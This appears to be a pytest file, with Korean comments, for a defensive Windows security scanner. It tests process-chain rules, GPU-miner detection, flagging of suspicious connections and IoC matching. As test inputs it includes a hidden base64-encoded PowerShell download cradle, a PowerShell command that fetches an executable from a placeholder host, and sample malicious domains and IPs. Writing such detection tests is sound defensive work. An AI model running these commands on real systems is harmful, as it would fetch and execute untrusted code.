"""보안 강화 테스트: 무엇이 무엇을 실행했나(문서 프로그램·런처), 그래픽카드 채굴, 인터넷 연결, IoC."""

from datetime import timedelta

import pytest

from logic_core.security.assistant import main_reason, notice_for
from logic_core.security.behavior import IocStore, chain_risk, is_public_ip, parse_ioc
from logic_core.security.probes import Connection, ProcInfo, gpu_by_pid
from logic_core.security.scanner import sha256_of
from tests.test_security_system import T0, FakeSystem, env, exe  # noqa: F401 (env는 fixture)

WIN = "C:/Windows/System32"


def proc(pid, name, path=None, parent=None, cmd=None, cpu=0.0):
    return ProcInfo(pid, name, path, cpu, parent, cmd)


# ── 실행 관계 규칙 ────────────────────────────────────
def test_office_running_powershell_is_high():
    word = proc(10, "WINWORD", "C:/Program Files/Microsoft Office/WINWORD.EXE")
    ps = proc(11, "powershell", f"{WIN}/powershell.exe", 10, "powershell -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAA==")
    r = chain_risk(ps, word)
    assert r.score == 9 and "문서 프로그램(워드)" in r.reasons[0] and "명령:" in r.reasons[0]
    assert chain_risk(proc(12, "cmd", f"{WIN}/cmd.exe", 10, "cmd /c dir"), word).score == 7


def test_hangul_and_pdf_readers_count_as_documents():
    assert chain_risk(proc(2, "mshta", parent=1), proc(1, "Hwp")).score >= 7
    assert chain_risk(proc(2, "rundll32", parent=1), proc(1, "AcroRd32")).score >= 7


def test_launcher_rules():
    steam = proc(1, "steam", "C:/Program Files (x86)/Steam/steam.exe")
    plain_cmd = chain_risk(proc(2, "cmd", f"{WIN}/cmd.exe", 1, "cmd /c install.bat"), steam)
    shady = chain_risk(proc(3, "powershell", f"{WIN}/powershell.exe", 1, "powershell iwr http://x/a.exe -OutFile a.exe"), steam)
    assert plain_cmd.score == 4 and shady.score == 8
    # 다른 드라이브의 게임은 정상 (스팀 라이브러리)
    assert chain_risk(proc(4, "Game", "D:/SteamLibrary/steamapps/common/Game/Game.exe", 1), steam) is None
    # AppData·Temp의 프로그램을 실행하면 수상
    r = chain_risk(proc(5, "upd", "C:/Users/me/AppData/Local/Temp/upd.exe", 1), steam)
    assert r.score == 2 and "AppData·Temp" in r.reasons[0]


def test_normal_parents_are_ignored():
    explorer = proc(1, "explorer", f"{WIN}/../explorer.exe")
    assert chain_risk(proc(2, "powershell", f"{WIN}/powershell.exe", 1), explorer) is None
    assert chain_risk(proc(2, "powershell", parent=1), None) is None


# ── 실행 관계: 스캐너 ─────────────────────────────────
def test_scanner_finds_office_macro_chain(env):
    scanner, system, tmp = env
    word = proc(10, "WINWORD", str(exe(tmp, "Program Files/Office/WINWORD.EXE")))
    system.procs = [word]
    system.signed = {"WINWORD.EXE", "powershell.exe"}
    scanner.scan(T0)                                                   # 첫 확인: 기록만
    ps = proc(11, "powershell", str(exe(tmp, "Windows/System32/powershell.exe")), 10, "powershell -enc AAAA")
    system.procs = [word, ps]
    [f] = scanner.scan(T0)                                             # 처음 보는 프로그램 알림과 겹치지 않고 하나만
    assert f.source == "chain" and f.level == "high" and f.pid == 11
    assert "문서 프로그램(워드)" in main_reason(f)
    assert "수상한 방식으로" in notice_for(f).text
    system.procs = [word, ps]
    assert scanner.scan(T0) == []                                      # 같은 프로세스는 다시 알리지 않음


# ── 그래픽카드 채굴 ───────────────────────────────────
def test_gpu_counter_parsing():
    samples = [{"I": "pid_1234_luid_0x0_engtype_3D", "V": 20}, {"I": "pid_1234_luid_0x0_engtype_Compute_0", "V": 97},
               {"I": "pid_99_luid_x_engtype_VideoDecode", "V": 150}, {"I": "이상한 값", "V": 50}]
    assert gpu_by_pid(samples) == {1234: 97.0, 99: 100.0}


def test_gpu_miner_detected_while_owner_away(env):
    scanner, system, tmp = env
    miner = proc(50, "svch0st", str(exe(tmp, "AppData/Roaming/gpu/svch0st.exe")))
    system.procs = [miner]
    usage = {50: 98.0}
    scanner.probes.gpu_usage = lambda: dict(usage)
    scanner._known_pids = {50}
    scanner.state.seen_processes = [miner.path.lower()]
    system.idle = 600
    for minute in range(0, 12):
        found = scanner.scan(T0 + timedelta(minutes=minute))
        gpu = [f for f in found if f.source == "gpu"]
        if gpu:
            break
    assert gpu and gpu[0].level == "high" and minute >= 10
    assert "그래픽카드" in notice_for(gpu[0]).text


def test_gpu_not_checked_while_owner_uses_pc(env):
    scanner, system, tmp = env
    calls = []
    scanner.probes.gpu_usage = lambda: calls.append(1) or {50: 99.0}
    system.idle = 10                                                   # 게임 중
    for minute in range(15):
        scanner.scan(T0 + timedelta(minutes=minute))
    assert calls == []                                                 # GPU를 확인조차 하지 않음 (가볍게)


def test_signed_gpu_heavy_program_is_quiet(env):
    scanner, system, tmp = env
    game = proc(60, "Game", str(exe(tmp, "Games/Game.exe")))
    system.procs, system.signed, system.idle = [game], {"Game.exe"}, 600
    scanner.probes.gpu_usage = lambda: {60: 99.0}
    found = []
    for minute in range(15):
        found += scanner.scan(T0 + timedelta(minutes=minute))
    assert [f for f in found if f.source == "gpu"] == []


# ── 인터넷 연결 ───────────────────────────────────────
def test_is_public_ip():
    assert is_public_ip("8.8.8.8") and is_public_ip("2606:4700::1111")
    for ip in ("127.0.0.1", "192.168.0.10", "10.1.2.3", "::1", "169.254.1.1", "0.0.0.0", "zzz"):
        assert not is_public_ip(ip)


def net_env(env, signed=False, where="AppData/Local/Temp/tool.exe"):
    scanner, system, tmp = env
    p = proc(70, "tool", str(exe(tmp, where)))
    system.procs = [p]
    if signed:
        system.signed = {p.path.replace("\\", "/").rsplit("/", 1)[-1]}
    scanner._known_pids = {70}
    scanner.state.seen_processes = [p.path.lower()]
    return scanner, system, p


def test_unsigned_program_in_temp_connected_is_reported_once(env):
    scanner, system, p = net_env(env)
    scanner.probes.connections = lambda: [Connection(70, "45.33.32.156", 443), Connection(70, "45.33.32.156", 8443)]
    scanner._scan_count = 0                                            # 다음이 인터넷 확인 차례
    [f] = scanner.scan(T0)
    assert f.source == "network" and "45.33.32.156:443" in " ".join(f.reasons)
    for _ in range(6):                                                 # 다음 확인 때도 다시 알리지 않음
        assert [x for x in scanner.scan(T0) if x.source == "network"] == []


def test_network_quiet_cases(env):
    scanner, system, p = net_env(env, signed=True)                     # 서명 있음
    scanner.probes.connections = lambda: [Connection(70, "45.33.32.156", 443)]
    scanner._scan_count = 0
    assert scanner.scan(T0) == []
    scanner2, system2, p2 = net_env(env, where="Program Files/Tool/tool2.exe")   # 일반 설치 위치
    scanner2.probes.connections = lambda: [Connection(70, "45.33.32.156", 443)]
    scanner2._scan_count = 0
    assert scanner2.scan(T0) == []


def test_local_connections_ignored(env):
    scanner, system, p = net_env(env)
    scanner.probes.connections = lambda: [Connection(70, "192.168.0.5", 445), Connection(70, "127.0.0.1", 80)]
    scanner._scan_count = 0
    assert scanner.scan(T0) == []


# ── IoC ───────────────────────────────────────────────
def test_parse_ioc_formats():
    h = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    assert parse_ioc(h.upper() + "  # EICAR") == ("hash", h)
    assert parse_ioc("203.0.113.50") == ("ip", "203.0.113.50")
    assert parse_ioc("203.0.113.50:4444,botnet") == ("ip", "203.0.113.50")
    assert parse_ioc("evil-example[.]com") == ("domain", "evil-example.com")
    assert parse_ioc("hxxps://bad[.]example.org/payload.exe") == ("domain", "bad.example.org")
    assert parse_ioc('"sha256_hash","file_name"') == (None, "")       # CSV 머리줄은 무시
    assert parse_ioc("# 설명") == (None, "") and parse_ioc("") == (None, "")


def test_ioc_store_reload_and_subdomain_match(tmp_path):
    store = IocStore(tmp_path / "ioc")
    store.refresh()
    assert store.count == 0
    (tmp_path / "ioc").mkdir()
    (tmp_path / "ioc" / "list.txt").write_text("evil.com\n1.2.3.4\n", encoding="utf-8")
    store.refresh()
    assert store.count == 2 and store.match_ip("1.2.3.4")
    assert store.match_domain("cdn.a.evil.com") == "evil.com" and store.match_domain("notevil.com") is None
    (tmp_path / "ioc" / "list.txt").write_text("other.net\n", encoding="utf-8")
    store.refresh()
    assert store.count == 1 and store.match_domain("evil.com") is None   # 파일이 바뀌면 다시 읽음


def test_ioc_hash_on_new_file_even_if_signed(env):
    scanner, system, tmp = env
    watch = tmp / "Downloads"
    watch.mkdir()
    scanner.set_folders([str(watch)])
    scanner.scan(T0)
    bad = watch / "free_game.exe"
    bad.write_bytes(b"MZ-known-bad")
    system.signed = {"free_game.exe"}                                  # 서명이 있어도
    (scanner.ioc.folder).mkdir(parents=True)
    (scanner.ioc.folder / "hashes.txt").write_text(sha256_of(bad) + "\n", encoding="utf-8")
    [f] = scanner.scan(T0)
    assert f.source == "ioc" and f.level == "high" and "IoC" in f.reasons[0]
    assert "알려진 악성 정보" in notice_for(f).text


def test_connection_to_ioc_domain_found_even_for_signed_program(env):
    scanner, system, p = net_env(env, signed=True, where="Program Files/Browser/browser.exe")
    scanner.ioc.folder.mkdir(parents=True)
    (scanner.ioc.folder / "domains.txt").write_text("c2-example.net\n", encoding="utf-8")
    scanner.probes.connections = lambda: [Connection(70, "104.16.1.1", 443)]
    scanner.probes.dns_cache = lambda: {"104.16.1.1": {"update.c2-example.net"}}
    scanner._scan_count = 0
    [f] = scanner.scan(T0)
    assert f.source == "ioc" and f.level == "high"
    assert "악성 도메인 c2-example.net" in f.reasons[0] and "update.c2-example.net" in " ".join(f.reasons)
    scanner._scan_count = 0
    assert [x for x in scanner.scan(T0) if x.source == "ioc"] == []    # 같은 연결은 한 번만
